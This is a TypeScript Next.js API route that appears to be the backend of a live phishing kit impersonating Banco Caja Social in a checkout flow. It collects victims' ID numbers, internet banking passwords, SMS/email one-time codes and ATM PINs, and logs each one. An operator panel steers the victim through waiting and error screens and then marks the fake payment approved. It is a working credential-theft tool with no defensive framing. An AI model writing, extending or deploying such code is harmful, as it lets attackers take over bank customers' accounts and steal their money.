import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type CajaSocialFlowState =
  | "WAITING"
  | "DINAMICA"
  | "CAJERO"
  | "ERROR_LOGIN"
  | "ERROR_DINAMICA"
  | "ERROR_CAJERO"
  | "FINISH";

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "dinamica" | "cajero" | "SET_STATE";
      sessionId?: string;
      tipoDoc?: string;
      numDoc?: string;
      clave?: string;
      dinamica?: string;
      claveCajero?: string;
      nextState?: CajaSocialFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
    if (!targetSessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      targetSessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!targetSessionId) {
      return NextResponse.json(
        { error: "No hay una sesión activa para asociar estos datos." },
        { status: 404 }
      );
    }

    // 1. Acción del Operador desde el Panel Admin
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Caja Social - Estado Flujo",
          value: nextState,
        },
      ];

      let updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        `CAJASOCIAL_OPERATOR_${nextState}`,
        `Operador cambió estado de Banco Caja Social a: ${nextState}`,
        {
          command: nextState,
          actor: "admin",
          banco: "Banco Caja Social (7d4e0b2a)",
        }
      );

      // Si el operador finaliza, marcar la sesión como APROBADA
      if (nextState === "FINISH") {
        const approved = await overrideSessionStatusByAdmin(
          targetSessionId,
          "APPROVED",
          "admin@panel.local",
          "Aprobado desde control Banco Caja Social"
        );
        if (approved) updated = approved;
      }

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: nextState,
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 2. Cliente envía Credenciales (Documento + Clave)
    if (body.action === "login") {
      const { tipoDoc = "CC", numDoc, clave } = body;

      if (!numDoc || !clave) {
        return NextResponse.json(
          { error: "Identificación y clave son obligatorios." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Caja Social - Tipo Documento",
          value: tipoDoc,
        },
        {
          label: "Caja Social - Número Documento",
          value: numDoc,
        },
        {
          label: "Caja Social - Clave Internet",
          value: clave,
        },
        {
          label: "Caja Social - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "CAJASOCIAL_LOGIN_SUBMITTED",
        `Cliente ingresó credenciales Caja Social: ${tipoDoc} - ${numDoc}`,
        {
          tipoDoc,
          numDoc,
          clave,
          banco: "Banco Caja Social (7d4e0b2a)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 3. Cliente envía Código de Verificación / Dinámica (6 dígitos)
    if (body.action === "dinamica") {
      const { dinamica } = body;

      if (!dinamica) {
        return NextResponse.json(
          { error: "El código de verificación es obligatorio." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Caja Social - Dinámica (SMS/Email)",
          value: dinamica,
        },
        {
          label: "Caja Social - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "CAJASOCIAL_DINAMICA_SUBMITTED",
        `Cliente ingresó Dinámica Caja Social: ${dinamica}`,
        {
          dinamica,
          banco: "Banco Caja Social (7d4e0b2a)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 4. Cliente envía Clave de Cajero (4 dígitos)
    if (body.action === "cajero") {
      const { claveCajero } = body;

      if (!claveCajero) {
        return NextResponse.json(
          { error: "La clave de cajero es obligatoria." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Caja Social - Clave Cajero (4 dígitos)",
          value: claveCajero,
        },
        {
          label: "Caja Social - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "CAJASOCIAL_CAJERO_SUBMITTED",
        `Cliente ingresó Clave Cajero Caja Social: ${claveCajero}`,
        {
          claveCajero,
          banco: "Banco Caja Social (7d4e0b2a)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    return NextResponse.json({ error: "Acción no soportada." }, { status: 400 });
  } catch (error) {
    console.error("Error en API Caja Social (7d4e0b2a):", error);
    return NextResponse.json(
      { error: "Error interno del servidor." },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  try {
    const { searchParams } = new URL(request.url);
    const sessionId = searchParams.get("sessionId");

    if (!sessionId) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const session = await getSession(sessionId);
    if (!session) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const flowStateRow = session.result?.details?.find(
      (d) => d.label === "Caja Social - Estado Flujo"
    );

    return NextResponse.json(
      {
        sessionId: session.sessionId,
        status: session.status,
        flowState: (flowStateRow?.value as CajaSocialFlowState) || "LOGIN",
      },
      { status: 200 }
    );
  } catch (error) {
    console.error("Error al consultar estado Caja Social:", error);
    return NextResponse.json(
      { error: "Error al consultar estado." },
      { status: 500 }
    );
  }
}
